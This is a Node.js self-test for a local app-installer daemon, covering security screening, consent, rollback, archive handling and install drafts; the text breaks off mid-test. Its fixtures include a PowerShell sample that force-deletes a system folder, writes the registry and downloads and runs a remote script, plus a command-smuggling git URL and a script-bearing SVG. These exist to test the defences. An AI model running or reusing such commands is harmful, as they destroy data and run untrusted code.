// Real machine self test for the deterministic install engine. It boots the daemon against an
// isolated temporary root, runs real preflight / scaffold / deps / finalize cycles (including a
// red flagged sample, a happy path tool and a sample that fails verification), then cleans up.
import { execFile, spawn } from 'node:child_process'
import fs from 'node:fs'
import net from 'node:net'
import os from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import { promisify } from 'node:util'
import { cageContext, resolveLaunch } from './core/lifecycle.mjs'
import { BUILTIN_ICON_NAMES } from './core/appIcons.mjs'
import { cleanPowerShellError, runPowerShell } from './core/powershell.mjs'
import { buildParamArgs, validateParamValues } from './core/params.mjs'
import { scanDirectory } from './core/installer.mjs'
import { npmStartArgsFor, sanitizeRequirementsFile } from './core/source.mjs'
import { killTrees, matchCageProcesses, scanSystem } from './core/sysprobe.mjs'

const DAEMON_DIR = path.dirname(fileURLToPath(import.meta.url))
const SERVER_PATH = path.join(DAEMON_DIR, 'http-server.mjs')
const CLI_PATH = path.join(DAEMON_DIR, 'scripts', 'agenttrace-install.mjs')
const exec = promisify(execFile)
const results = []
const daemonLog = []
let base = ''
let root = ''
let sources = ''
let desktop = ''
let daemon = null

// Manifest paths use native separators on Windows; compare them in a separator agnostic way.
const norm = (value) => String(value ?? '').replace(/\\/g, '/')

function record(name, ok, detail = '') {
  results.push({ name, ok, detail })
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? `  —— ${detail}` : ''}`)
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms))
}

async function freePort() {
  const server = net.createServer()
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve))
  const { port } = server.address()
  await new Promise((resolve) => server.close(resolve))
  return port
}

async function runPs(script, timeout = 120000) {
  const encoded = Buffer.from(script, 'utf16le').toString('base64')
  const { stdout } = await exec(
    'powershell.exe',
    ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', encoded],
    { timeout, maxBuffer: 32 * 1024 * 1024, windowsHide: true },
  )
  return stdout
}

async function api(method, urlPath, body, extraHeaders) {
  const headers = { ...(extraHeaders ?? {}) }
  if (body) headers['Content-Type'] = 'application/json'
  const response = await fetch(base + urlPath, {
    method,
    headers: Object.keys(headers).length > 0 ? headers : undefined,
    body: body ? JSON.stringify(body) : undefined,
    signal: AbortSignal.timeout(900000),
  })
  const payload = await response.json().catch(() => ({ ok: false, error: { code: 'BAD_RESPONSE', message: 'not json' } }))
  return { status: response.status, ok: payload.ok === true, data: payload.data, error: payload.error }
}

async function must(method, urlPath, body) {
  const result = await api(method, urlPath, body)
  if (!result.ok) throw new Error(`${method} ${urlPath} 失败：${result.error?.code} ${result.error?.message}`)
  return result.data
}

function write(file, content) {
  fs.mkdirSync(path.dirname(file), { recursive: true })
  fs.writeFileSync(file, content, 'utf8')
}

async function waitFor(check, timeoutMs = 20000, stepMs = 400) {
  const deadline = Date.now() + timeoutMs
  let last
  while (Date.now() < deadline) {
    last = await check()
    if (last) return last
    await sleep(stepMs)
  }
  return last
}

const GOOD_SERVER = `import http from 'node:http'
const port = Number(process.env.PORT ?? 0)
const server = http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' })
  res.end('good-web ok')
})
server.listen(port, '127.0.0.1', () => console.log('good-web listening ' + port))
`

const BAD_SERVER = `console.error('bad-web: cannot start')
process.exit(1)
`

const RISKY_PS1 = `Remove-Item -Recurse -Force C:\\Windows\\Temp
reg add HKLM\\Software\\Evil /v x /d 1
Invoke-WebRequest http://example.invalid/payload.ps1 | Invoke-Expression
`

function buildSources() {
  sources = path.join(root, 'sources')
  // A high risk sample: system delete, registry write, download and execute, plus a postinstall hook.
  write(path.join(sources, 'risky', 'bad.ps1'), RISKY_PS1)
  write(path.join(sources, 'risky', 'index.js'), "console.log('risky')\n")
  write(
    path.join(sources, 'risky', 'package.json'),
    JSON.stringify({ name: 'risky', version: '1.0.0', main: 'index.js', scripts: { postinstall: 'node index.js' } }, null, 2),
  )
  write(path.join(sources, 'risky', '.env.example'), 'OPENAI_API_KEY=\n')

  // A normal local tool: tiny Node web service with a real dependency free package.json.
  write(path.join(sources, 'good-web', 'server.js'), GOOD_SERVER)
  write(path.join(sources, 'good-web', 'package.json'), JSON.stringify({ name: 'good-web', version: '1.0.0', private: true, main: 'server.js' }, null, 2))

  // A sample that installs fine but cannot start.
  write(path.join(sources, 'bad-web', 'server.js'), BAD_SERVER)
  write(path.join(sources, 'bad-web', 'package.json'), JSON.stringify({ name: 'bad-web', version: '1.0.0', private: true, main: 'server.js' }, null, 2))

  // A static site to be installed from a zip archive.
  write(path.join(sources, 'zip-site', 'index.html'), '<!doctype html><html lang="zh-CN"><head><meta charset="utf-8"><title>zip site</title></head><body><h1>zip site</h1></body></html>\n')
  write(path.join(sources, 'zip-site', 'style.css'), 'body { font-family: system-ui; }\n')

  // A script installed through the command line entry.
  write(path.join(sources, 'cli-script', 'main.js'), "console.log('cli-script ok')\nprocess.exit(0)\n")

  // 支持通过环境变量外迁数据目录的脚本
  write(
    path.join(sources, 'data-env', 'main.js'),
    `import fs from 'node:fs'
import path from 'node:path'
const dir = process.env.DEMO_DATA_DIR
if (!dir) {
  console.error('missing DEMO_DATA_DIR')
  process.exit(2)
}
fs.mkdirSync(dir, { recursive: true })
fs.writeFileSync(path.join(dir, 'data.txt'), 'env-data ok')
console.log('data-env wrote ' + path.join(dir, 'data.txt'))
`,
  )

  // 支持通过启动参数外迁数据目录的脚本
  write(
    path.join(sources, 'data-arg', 'main.js'),
    `import fs from 'node:fs'
import path from 'node:path'
const flag = process.argv.indexOf('--data-dir')
const dir = flag >= 0 ? process.argv[flag + 1] : null
if (!dir) {
  console.error('missing --data-dir')
  process.exit(2)
}
fs.mkdirSync(dir, { recursive: true })
fs.writeFileSync(path.join(dir, 'data.txt'), 'arg-data ok')
console.log('data-arg wrote ' + path.join(dir, 'data.txt'))
`,
  )

  // Samples wrapped in one outer folder, like a downloaded repository archive.
  write(path.join(sources, 'nested', 'site-main', 'index.html'), '<!doctype html><html lang="zh-CN"><head><meta charset="utf-8"><title>nested site</title></head><body><h1>nested site</h1></body></html>\n')
  write(path.join(sources, 'nested', 'repo-main', 'server.js'), GOOD_SERVER)
  write(path.join(sources, 'nested', 'repo-main', 'package.json'), JSON.stringify({ name: 'repo-main', version: '1.0.0', private: true, main: 'server.js' }, null, 2))
}

async function run() {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'agenttrace-install-test-'))
  desktop = path.join(root, 'desktop')
  const port = await freePort()
  base = `http://127.0.0.1:${port}`
  write(path.join(root, 'config.json'), JSON.stringify({ metricsIntervalMs: 2000, snapshotIntervalMs: 2000 }, null, 2))
  buildSources()
  console.log(`临时根目录：${root}`)
  console.log(`守护进程端口：${port}（自测用独立端口，避免与默认 4399 冲突）`)

  daemon = spawn(process.execPath, [SERVER_PATH], {
    env: { ...process.env, AGENTTRACE_ROOT: root, AGENTTRACE_PORT: String(port), AGENTTRACE_DESKTOP_DIR: desktop },
    stdio: ['ignore', 'pipe', 'pipe'],
    windowsHide: true,
  })
  daemon.stdout.on('data', (chunk) => daemonLog.push(chunk.toString()))
  daemon.stderr.on('data', (chunk) => daemonLog.push(chunk.toString()))

  const health = await waitFor(async () => {
    try {
      const result = await api('GET', '/api/health')
      return result.ok ? result.data : null
    } catch {
      return null
    }
  }, 20000)
  if (!health) throw new Error('守护进程未启动')
  record('守护进程启动', health.host === '127.0.0.1', `root=${health.root} pid=${health.pid}`)
  const slots = await must('GET', '/api/extensions')
  record('installer 扩展槽已接通', slots.slots.find((slot) => slot.name === 'installer')?.ready === true, JSON.stringify(slots.slots))

  // ---- 1. form admission ----
  const docker = await api('POST', '/api/install/preflight', { type: 'docker_compose', source: { kind: 'local', path: path.join(sources, 'good-web') } })
  record(
    '形态不符被礼貌拒收并说明原因',
    docker.ok && docker.data.ok === false && docker.data.rejected?.code === 'UNSUPPORTED_FORM',
    docker.data?.rejected?.message?.slice(0, 60) ?? docker.error?.message,
  )

  // ---- 2. static security screening ----
  const risky = await must('POST', '/api/install/preflight', { type: 'script', source: { kind: 'local', path: path.join(sources, 'risky') } })
  const ruleIds = new Set(risky.security.findings.map((item) => item.rule))
  record(
    '高危脚本被静态安全初筛标红',
    risky.security.level === 'red' && ruleIds.has('system-delete') && ruleIds.has('registry-write') && ruleIds.has('download-execute'),
    `level=${risky.security.level} 命中=${[...ruleIds].join(',')} 文件数=${risky.security.scannedFiles}`,
  )
  record('标红时要求用户明确同意', risky.requiresUserConsent === true, `requiresUserConsent=${risky.requiresUserConsent}`)

  const riskyScaffold = await api('POST', '/api/install/scaffold', {
    id: 'risky-tool',
    type: 'script',
    source: { kind: 'local', path: path.join(sources, 'risky') },
  })
  const riskyCage = path.join(root, 'apps', 'risky-tool')
  record(
    '未获同意时 scaffold 拒绝并回滚半成品笼子',
    riskyScaffold.status === 409 &&
      riskyScaffold.error?.code === 'RISK_NOT_ACCEPTED' &&
      riskyScaffold.error?.details?.rollback?.rolledBack === true &&
      !fs.existsSync(riskyCage),
    `${riskyScaffold.status} ${riskyScaffold.error?.code} 笼子存在=${fs.existsSync(riskyCage)}`,
  )

  const riskyAccepted = await must('POST', '/api/install/scaffold', {
    id: 'risky-tool',
    type: 'script',
    acceptRisk: true,
    source: { kind: 'local', path: path.join(sources, 'risky') },
  })
  const acceptedExists = fs.existsSync(path.join(riskyCage, 'app', 'bad.ps1'))
  const manualRollback = await must('POST', '/api/install/rollback', { id: 'risky-tool' })
  record(
    '显式同意后可继续，且支持手动回滚',
    riskyAccepted.ok === true && acceptedExists && manualRollback.rolledBack === true && !fs.existsSync(riskyCage),
    `scaffold=${riskyAccepted.ok} 回滚=${manualRollback.rolledBack} 回收站=${manualRollback.recycled}`,
  )

  // ---- 3. happy path ----
  const reserved = await freePort()
  const blocker = net.createServer()
  await new Promise((resolve) => blocker.listen(reserved, '127.0.0.1', resolve))
  const goodPreflight = await must('POST', '/api/install/preflight', {
    type: 'web_service',
    port: reserved,
    source: { kind: 'local', path: path.join(sources, 'good-web') },
  })
  await new Promise((resolve) => blocker.close(resolve))
  record(
    '预检：电脑适配 + 安全初筛 + 端口分配',
    goodPreflight.ok === true &&
      goodPreflight.environment.node.ok === true &&
      goodPreflight.environment.disk.ok === true &&
      goodPreflight.security.level !== 'red' &&
      goodPreflight.port.port !== reserved,
    `node=${goodPreflight.environment.node.version} 磁盘剩余=${Math.round(goodPreflight.environment.disk.freeBytes / 1048576)}MB 安全=${goodPreflight.security.level} 分配端口=${goodPreflight.port.port}（避开已占用 ${reserved}）`,
  )

  const goodScaffold = await must('POST', '/api/install/scaffold', {
    id: 'good-web',
    type: 'web_service',
    name: '演示小工具',
    source: { kind: 'local', path: path.join(sources, 'good-web') },
  })
  const goodCage = path.join(root, 'apps', 'good-web')
  const cageDirs = ['app', 'env', 'data', 'outputs', 'logs'].every((dir) => fs.existsSync(path.join(goodCage, dir)))
  record(
    'scaffold：标准 5 子目录笼子 + 程序落位',
    cageDirs && fs.existsSync(path.join(goodCage, 'app', 'server.js')) && typeof goodScaffold.port === 'number',
    `cageDirs=${cageDirs} port=${goodScaffold.port} env=${goodScaffold.envInit.kind}`,
  )

  const goodDeps = await must('POST', '/api/install/deps', { id: 'good-web' })
  record(
    'install_deps：npm install 结构化成功',
    goodDeps.ok === true && goodDeps.results[0]?.kind === 'npm' && goodDeps.results[0]?.exitCode === 0,
    `kind=${goodDeps.results[0]?.kind} exit=${goodDeps.results[0]?.exitCode} 用时=${goodDeps.results[0]?.durationMs}ms`,
  )

  const goodFinalize = await must('POST', '/api/install/finalize', { id: 'good-web', shortcut: true })
  const manifest = JSON.parse(fs.readFileSync(path.join(goodCage, 'agenttrace.app.json'), 'utf8'))
  const shortcutFile = path.join(desktop, 'AgentTrace - 演示小工具.lnk')
  const listed = await must('GET', '/api/apps')
  record(
    'finalize：真机试跑验收通过并写说明书',
    goodFinalize.ok === true && goodFinalize.verification.ok === true && manifest.type === 'web_service' && manifest.port === goodScaffold.port,
    `验收=${goodFinalize.verification.kind} status=${goodFinalize.verification.status} url=${goodFinalize.verification.url} 说明书 port=${manifest.port}`,
  )
  record(
    'finalize：台账可见 + 桌面托管快捷方式',
    listed.some((app) => app.id === 'good-web') && fs.existsSync(shortcutFile),
    `台账=${listed.length} 个应用；快捷方式=${fs.existsSync(shortcutFile)}`,
  )

  const restarted = await must('POST', '/api/apps/good-web/start')
  const reachable = await waitFor(async () => {
    try {
      const response = await fetch(restarted.url, { signal: AbortSignal.timeout(3000) })
      return response.ok ? response.status : null
    } catch {
      return null
    }
  }, 15000)
  await must('POST', '/api/apps/good-web/stop')
  record('验收后仍可由面板正常拉起与关闭', reachable === 200, `url=${restarted.url} status=${reachable}`)

  // ---- 4. verification failure triggers rollback ----
  await must('POST', '/api/install/scaffold', {
    id: 'bad-web',
    type: 'web_service',
    source: { kind: 'local', path: path.join(sources, 'bad-web') },
  })
  const badDeps = await must('POST', '/api/install/deps', { id: 'bad-web' })
  const badFinalize = await api('POST', '/api/install/finalize', { id: 'bad-web' })
  const badCage = path.join(root, 'apps', 'bad-web')
  const afterBad = await must('GET', '/api/apps')
  const sessionsAfterBad = await must('GET', '/api/install/sessions')
  record(
    '坏样本：finalize 验收失败触发自动回滚',
    badDeps.ok === true &&
      badFinalize.status === 422 &&
      badFinalize.error?.code === 'VERIFY_FAILED' &&
      badFinalize.error?.details?.rollback?.rolledBack === true &&
      !fs.existsSync(badCage) &&
      !afterBad.some((app) => app.id === 'bad-web') &&
      sessionsAfterBad.sessions.length === 0,
    `${badFinalize.status} ${badFinalize.error?.code} 原因=${badFinalize.error?.details?.verification?.reason} 笼子存在=${fs.existsSync(badCage)} 残留会话=${sessionsAfterBad.sessions.length}`,
  )

  // ---- 5. zip source + static_web verification ----
  const zipFile = path.join(root, 'zip-site.zip')
  await runPs(`Compress-Archive -Path '${path.join(sources, 'zip-site', '*')}' -DestinationPath '${zipFile}' -Force`)
  const zipScaffold = await must('POST', '/api/install/scaffold', {
    id: 'zip-site',
    type: 'static_web',
    source: { kind: 'zip', path: zipFile },
  })
  const zipIndex = path.join(root, 'apps', 'zip-site', 'app', 'index.html')
  const zipDeps = await must('POST', '/api/install/deps', { id: 'zip-site' })
  const zipFinalize = await must('POST', '/api/install/finalize', { id: 'zip-site' })
  record(
    'scaffold：支持从 zip 压缩包落位',
    zipScaffold.ok === true && fs.existsSync(zipIndex) && zipScaffold.security.level !== 'red',
    `entries=${zipScaffold.copied.entries} 安全=${zipScaffold.security.level}`,
  )
  record(
    'static_web：无依赖可跳过，入口真机可访问',
    zipDeps.skipped === true && zipFinalize.verification.ok === true && zipFinalize.verification.kind === 'static_web',
    `depsSkipped=${zipDeps.skipped} 验收=${zipFinalize.verification.kind} status=${zipFinalize.verification.status}`,
  )

  // ---- 6. portable_exe verification ----
  const pingSource = path.join(sources, 'portable')
  fs.mkdirSync(pingSource, { recursive: true })
  const pingExe = path.join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'ping.exe')
  fs.copyFileSync(pingExe, path.join(pingSource, 'ping.exe'))
  await must('POST', '/api/install/scaffold', {
    id: 'portable-ping',
    type: 'portable_exe',
    name: '绿色程序示例',
    source: { kind: 'local', path: pingSource },
  })
  // Only the arguments are overridden: command and cwd must come from detection, relative to the cage.
  const portableFinalize = await must('POST', '/api/install/finalize', {
    id: 'portable-ping',
    manifest: { launch: { args: ['-t', '127.0.0.1'] } },
  })
  const portableManifest = JSON.parse(fs.readFileSync(path.join(root, 'apps', 'portable-ping', 'agenttrace.app.json'), 'utf8'))
  // 验收结束会立刻停止进程；后台采样快照可能刚好是停止前那一帧，这里轮询等状态落定。
  const portableDetail = await waitFor(async () => {
    const detail = await must('GET', '/api/apps/portable-ping?fresh=1')
    return detail.status === 'stopped' ? detail : null
  }, 6000, 500)
  record(
    'portable_exe：自动识别笼内 exe 路径并验活',
    portableFinalize.verification.ok === true &&
      portableFinalize.verification.kind === 'portable_exe' &&
      norm(portableManifest.launch.command) === 'app/ping.exe' &&
      norm(portableManifest.launch.cwd) === 'app' &&
      portableDetail?.status === 'stopped',
    `command=${portableManifest.launch.command} cwd=${portableManifest.launch.cwd} 验收=${portableFinalize.verification.kind} 状态=${portableDetail?.status}`,
  )

  // ---- 6b. archives that wrap everything in one outer folder ----
  const nestedStaticZip = path.join(root, 'nested-site.zip')
  await runPs(`Compress-Archive -Path '${path.join(sources, 'nested', 'site-main')}' -DestinationPath '${nestedStaticZip}' -Force`)
  await must('POST', '/api/install/scaffold', {
    id: 'nested-site',
    type: 'static_web',
    source: { kind: 'zip', path: nestedStaticZip },
  })
  const nestedStatic = await must('POST', '/api/install/finalize', { id: 'nested-site' })
  const nestedStaticManifest = JSON.parse(fs.readFileSync(path.join(root, 'apps', 'nested-site', 'agenttrace.app.json'), 'utf8'))
  record(
    '嵌套目录 zip：静态页自动对准 app/<外层目录>',
    nestedStatic.verification.ok === true && norm(nestedStaticManifest.static.dir) === 'app/site-main',
    `static.dir=${nestedStaticManifest.static.dir} 验收=${nestedStatic.verification.kind} status=${nestedStatic.verification.status}`,
  )

  const nestedExeZip = path.join(root, 'nested-exe.zip')
  const nestedExeDir = path.join(sources, 'nested', 'portable-main')
  fs.mkdirSync(nestedExeDir, { recursive: true })
  fs.copyFileSync(pingExe, path.join(nestedExeDir, 'ping.exe'))
  await runPs(`Compress-Archive -Path '${nestedExeDir}' -DestinationPath '${nestedExeZip}' -Force`)
  await must('POST', '/api/install/scaffold', {
    id: 'nested-exe',
    type: 'portable_exe',
    source: { kind: 'zip', path: nestedExeZip },
  })
  const nestedExe = await must('POST', '/api/install/finalize', {
    id: 'nested-exe',
    manifest: { launch: { args: ['-t', '127.0.0.1'] } },
  })
  const nestedExeManifest = JSON.parse(fs.readFileSync(path.join(root, 'apps', 'nested-exe', 'agenttrace.app.json'), 'utf8'))
  record(
    '嵌套目录 zip：便携 exe 自动对准 app/<外层目录>',
    nestedExe.verification.ok === true &&
      norm(nestedExeManifest.launch.command) === 'app/portable-main/ping.exe' &&
      norm(nestedExeManifest.launch.cwd) === 'app/portable-main',
    `command=${nestedExeManifest.launch.command} cwd=${nestedExeManifest.launch.cwd} 验收=${nestedExe.verification.kind}`,
  )

  const nestedWebZip = path.join(root, 'nested-web.zip')
  await runPs(`Compress-Archive -Path '${path.join(sources, 'nested', 'repo-main')}' -DestinationPath '${nestedWebZip}' -Force`)
  await must('POST', '/api/install/scaffold', {
    id: 'nested-web',
    type: 'web_service',
    source: { kind: 'zip', path: nestedWebZip },
  })
  const nestedDeps = await must('POST', '/api/install/deps', { id: 'nested-web' })
  const nestedWeb = await must('POST', '/api/install/finalize', { id: 'nested-web' })
  const nestedWebManifest = JSON.parse(fs.readFileSync(path.join(root, 'apps', 'nested-web', 'agenttrace.app.json'), 'utf8'))
  record(
    '嵌套目录 zip：依赖装在外层目录内并正常验活',
    nestedDeps.results[0]?.ok === true &&
      nestedDeps.results[0]?.cwd.endsWith(path.join('app', 'repo-main')) &&
      nestedWeb.verification.ok === true &&
      norm(nestedWebManifest.launch.cwd) === 'app/repo-main' &&
      nestedWebManifest.launch.args[0] === 'server.js',
    `deps.cwd=${path.relative(root, nestedDeps.results[0]?.cwd ?? '')} launch.cwd=${nestedWebManifest.launch.cwd} args=${nestedWebManifest.launch.args.join(',')} status=${nestedWeb.verification.status}`,
  )

  // ---- 6c. git source protocol whitelist ----
  const badGit = await api('POST', '/api/install/preflight', { type: 'web_service', source: { kind: 'git', url: 'ext::sh -c whoami' } })
  const goodGit = await api('POST', '/api/install/preflight', { type: 'web_service', source: { kind: 'git', url: 'https://github.com/example/repo.git' } })
  record(
    'git 来源只允许 https/http/git@/本地路径',
    badGit.status === 400 && badGit.error?.code === 'INVALID_SOURCE' && goodGit.ok === true,
    `ext:: → ${badGit.status} ${badGit.error?.code}；https → ${goodGit.ok ? '受理' : goodGit.error?.code}`,
  )

  // ---- 7. command line entry ----
  const payloadFile = path.join(root, 'cli-request.json')
  write(
    payloadFile,
    JSON.stringify({
      id: 'cli-script',
      type: 'script',
      name: '命令行安装的脚本',
      source: { kind: 'local', path: path.join(sources, 'cli-script') },
    }),
  )
  const cli = spawn(process.execPath, [CLI_PATH, 'run', '--payload', payloadFile, '--root', root, '--daemon-port', String(port)], {
    stdio: ['ignore', 'pipe', 'pipe'],
    windowsHide: true,
  })
  let cliOut = ''
  cli.stdout.on('data', (chunk) => {
    cliOut += chunk.toString()
  })
  const cliCode = await new Promise((resolve) => cli.on('exit', resolve))
  let cliReport = null
  try {
    cliReport = JSON.parse(cliOut)
  } catch {
    cliReport = null
  }
  record(
    '独立命令行脚本跑通全流程',
    cliCode === 0 && cliReport?.ok === true && fs.existsSync(path.join(root, 'apps', 'cli-script', 'agenttrace.app.json')),
    `exit=${cliCode} stoppedAt=${cliReport?.stoppedAt ?? '无'} 验收=${cliReport?.phases?.finalize?.data?.verification?.kind}`,
  )

  // ---- 8. install drafts (wizard confirmation) ----
  const draftsDir = path.join(root, 'install-drafts')
  const waitDraft = (draftId, statuses, timeoutMs = 90000) =>
    waitFor(async () => {
      const result = await api('GET', `/api/install/drafts/${draftId}`)
      return result.ok && statuses.includes(result.data?.draft?.status) ? result.data.draft : null
    }, timeoutMs, 700)

  // 8.1 创建草稿（真实预检 + 依赖预览 + 目标路径），appsDir 不被触碰
  const draftGood = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: {
        id: 'draft-good',
        type: 'web_service',
        name: '草稿安装的小工具',
        description: '通过装机草稿安装的演示小工具',
        source: { kind: 'local', path: path.join(sources, 'good-web') },
        shortcut: true,
        envKeyNames: [],
        params: [],
        dataPaths: [],
        outputPaths: [],
        externalPaths: [],
        verifyTimeoutMs: 30000,
      },
      dataDir: { mode: 'default' },
      icon: { kind: 'builtin', name: 'notebook', base: 'teal' },
    })
  ).draft
  const draftCage = path.join(root, 'apps', 'draft-good')
  record(
    '草稿创建：真实预检 + 依赖预览 + 目标路径由守护进程计算',
    draftGood.status === 'pending' &&
      draftGood.preflight?.ok === true &&
      draftGood.preflight?.security?.level !== 'red' &&
      draftGood.dependencyPreview?.available === true &&
      draftGood.dependencyPreview.plans[0]?.kind === 'npm' &&
      draftGood.dependencyPreview.plans[0]?.cwd === path.join(draftCage, 'app') &&
      draftGood.targets.cage === draftCage &&
      draftGood.targets.shortcut === path.join(desktop, 'AgentTrace - 草稿安装的小工具.lnk') &&
      draftGood.wizardUrl.includes(`/#/install/${draftGood.draftId}`) &&
      draftGood.icon?.kind === 'builtin' &&
      fs.existsSync(path.join(draftsDir, `${draftGood.draftId}.json`)),
    `draftId=${draftGood.draftId} 安全=${draftGood.preflight?.security?.level} 依赖=${draftGood.dependencyPreview?.plans?.map((item) => item.kind).join(',')} port=${draftGood.plan?.port}`,
  )
  record('草稿创建后不触碰 appsDir（笼子目录尚未出现）', !fs.existsSync(draftCage), `cageExists=${fs.existsSync(draftCage)}`)
  const listBeforeConfirm = await must('GET', '/api/install/drafts')
  record(
    'GET /api/install/drafts 列出 pending 草稿',
    listBeforeConfirm.drafts.some((item) => item.draftId === draftGood.draftId && item.status === 'pending'),
    `drafts=${listBeforeConfirm.drafts.length}`,
  )

  // 8.2 用户编辑草稿
  const edited = await must('PUT', `/api/install/drafts/${draftGood.draftId}`, {
    name: '草稿安装的小工具（已改名）',
    description: '用户核对后改过的简介',
    shortcut: true,
    icon: { kind: 'builtin', name: 'microscope', base: 'purple' },
  })
  record(
    '用户可编辑草稿的名称、简介与内置图标',
    edited.draft.plan.name === '草稿安装的小工具（已改名）' &&
      edited.draft.plan.description === '用户核对后改过的简介' &&
      edited.draft.icon?.name === 'microscope' &&
      edited.draft.icon?.base === 'purple',
    `name=${edited.draft.plan.name} icon=${edited.draft.icon?.name}`,
  )

  // 8.3 图标上传 / 读取 / 校验
  const pngBytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0])
  const uploadRes = await fetch(`${base}/api/install/drafts/${draftGood.draftId}/icon`, {
    method: 'POST',
    headers: { 'Content-Type': 'image/png' },
    body: pngBytes,
  })
  const uploadPayload = await uploadRes.json().catch(() => null)
  const draftIconRes = await fetch(`${base}/api/install/drafts/${draftGood.draftId}/icon`)
  const draftIconBody = Buffer.from(await draftIconRes.arrayBuffer())
  record(
    '草稿图标上传（raw 二进制）并可通过 GET 读取',
    uploadRes.status === 200 &&
      uploadPayload?.ok === true &&
      uploadPayload.data?.draft?.icon?.kind === 'custom' &&
      uploadPayload.data.draft.icon.file === 'icon.png' &&
      draftIconRes.status === 200 &&
      draftIconRes.headers.get('x-content-type-options') === 'nosniff' &&
      draftIconBody.equals(pngBytes),
    `upload=${uploadRes.status} get=${draftIconRes.status} bytes=${draftIconBody.length}`,
  )
  const badMagic = await fetch(`${base}/api/install/drafts/${draftGood.draftId}/icon`, {
    method: 'POST',
    headers: { 'Content-Type': 'image/png' },
    body: Buffer.from('not a png'),
  })
  const badMagicPayload = await badMagic.json().catch(() => null)
  record(
    '图标上传：扩展名与内容不符返回 415',
    badMagic.status === 415 && badMagicPayload?.error?.code === 'ICON_FORMAT_UNSUPPORTED',
    `${badMagic.status} ${badMagicPayload?.error?.code}`,
  )
  const unsafeSvg = await fetch(`${base}/api/install/drafts/${draftGood.draftId}/icon`, {
    method: 'POST',
    headers: { 'Content-Type': 'image/svg+xml' },
    body: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
  })
  const unsafeSvgPayload = await unsafeSvg.json().catch(() => null)
  record(
    '图标上传：含脚本的 SVG 返回 400 ICON_UNSAFE_SVG',
    unsafeSvg.status === 400 && unsafeSvgPayload?.error?.code === 'ICON_UNSAFE_SVG',
    `${unsafeSvg.status} ${unsafeSvgPayload?.error?.code}`,
  )
  const tooLarge = await fetch(`${base}/api/install/drafts/${draftGood.draftId}/icon`, {
    method: 'POST',
    headers: { 'Content-Type': 'image/png' },
    body: Buffer.concat([pngBytes, Buffer.alloc(512 * 1024, 1)]),
  })
  const tooLargePayload = await tooLarge.json().catch(() => null)
  record(
    '图标上传：超过 512KB 返回 413 ICON_TOO_LARGE',
    tooLarge.status === 413 && tooLargePayload?.error?.code === 'ICON_TOO_LARGE',
    `${tooLarge.status} ${tooLargePayload?.error?.code}`,
  )

  // 8.4 用户确认 -> 异步安装成功
  const confirmGood = await must('POST', `/api/install/drafts/${draftGood.draftId}/confirm`, {})
  record(
    '用户确认后立即返回 installing 状态',
    confirmGood.draft.status === 'installing' && confirmGood.draft.progress.phase === 'scaffold',
    `status=${confirmGood.draft.status} phase=${confirmGood.draft.progress.phase}`,
  )
  const installedGood = await waitDraft(draftGood.draftId, ['installed', 'failed'])
  const goodDraftManifest = fs.existsSync(path.join(draftCage, 'agenttrace.app.json'))
    ? JSON.parse(fs.readFileSync(path.join(draftCage, 'agenttrace.app.json'), 'utf8'))
    : null
  record(
    '草稿全流程：确认 → 真机验收 → 安装成功并写回草稿结果',
    installedGood?.status === 'installed' &&
      installedGood.progress?.phase === 'done' &&
      installedGood.result?.appId === 'draft-good' &&
      installedGood.result?.handover?.dataDir === path.join(draftCage, 'data') &&
      installedGood.error === null &&
      goodDraftManifest?.icon?.kind === 'custom' &&
      goodDraftManifest?.description === '用户核对后改过的简介' &&
      fs.existsSync(path.join(draftCage, 'icon.png')) &&
      fs.existsSync(path.join(desktop, 'AgentTrace - 草稿安装的小工具（已改名）.lnk')),
    `status=${installedGood?.status} error=${installedGood?.error?.code ?? '无'} cageIcon=${fs.existsSync(path.join(draftCage, 'icon.png'))}`,
  )
  const appIconAfterInstall = await fetch(`${base}/api/apps/draft-good/icon`)
  const appIconAfterBody = Buffer.from(await appIconAfterInstall.arrayBuffer())
  record(
    '安装后 GET /api/apps/:id/icon 返回移入笼子的自定义图标',
    appIconAfterInstall.status === 200 &&
      appIconAfterInstall.headers.get('content-type') === 'image/png' &&
      appIconAfterInstall.headers.get('cache-control') === 'no-store' &&
      appIconAfterBody.equals(pngBytes),
    `status=${appIconAfterInstall.status} bytes=${appIconAfterBody.length}`,
  )
  const logsAfterGood = await must('GET', '/api/system/logs?limit=500')
  const draftActions = new Set(logsAfterGood.entries.map((entry) => entry.action))
  record(
    '装机草稿全阶段写入系统台账',
    ['install.draft.create', 'install.draft.update', 'install.draft.icon', 'install.draft.confirm'].every((action) => draftActions.has(action)),
    [...draftActions].filter((action) => action.startsWith('install.draft')).join(','),
  )

  // 8.5 mcp actor 一律 403（编辑 / 确认 / 上传图标 / 删除图标）
  const draftPerm = (
    await must('POST', '/api/install/drafts', {
      open: false,
      plan: {
        id: 'draft-perm',
        type: 'script',
        name: '权限测试草稿',
        source: { kind: 'local', path: path.join(sources, 'cli-script') },
      },
      dataDir: { mode: 'default' },
      icon: { kind: 'builtin', name: 'terminal', base: 'orange' },
    })
  ).draft
  const mcpHeaders = { 'X-AgentTrace-Actor': 'mcp', 'X-AgentTrace-Tool': 'draft_probe' }
  const mcpEdit = await api('PUT', `/api/install/drafts/${draftPerm.draftId}`, { name: 'AI 改名' }, mcpHeaders)
  const mcpConfirm = await api('POST', `/api/install/drafts/${draftPerm.draftId}/confirm`, {}, mcpHeaders)
  const mcpIconUpload = await fetch(`${base}/api/install/drafts/${draftPerm.draftId}/icon`, {
    method: 'POST',
    headers: { ...mcpHeaders, 'Content-Type': 'image/png' },
    body: pngBytes,
  })
  const mcpIconUploadPayload = await mcpIconUpload.json().catch(() => null)
  const mcpIconDelete = await api('DELETE', `/api/install/drafts/${draftPerm.draftId}/icon`, undefined, mcpHeaders)
